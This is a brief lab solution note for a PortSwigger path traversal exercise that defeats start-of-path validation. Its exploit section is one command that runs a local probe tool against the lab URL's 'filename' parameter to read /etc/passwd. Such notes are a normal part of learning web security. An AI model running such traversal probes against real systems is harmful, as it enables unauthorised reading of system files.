# File path traversal, validation of start of path

https://portswigger.net/web-security/file-path-traversal/lab-validate-start-of-path

## Exploit

1. `python -m lib.traversal.probe <lab-url> --path /image --param filename --file /etc/passwd`
2. Read the block whose body is the `/etc/passwd` text.
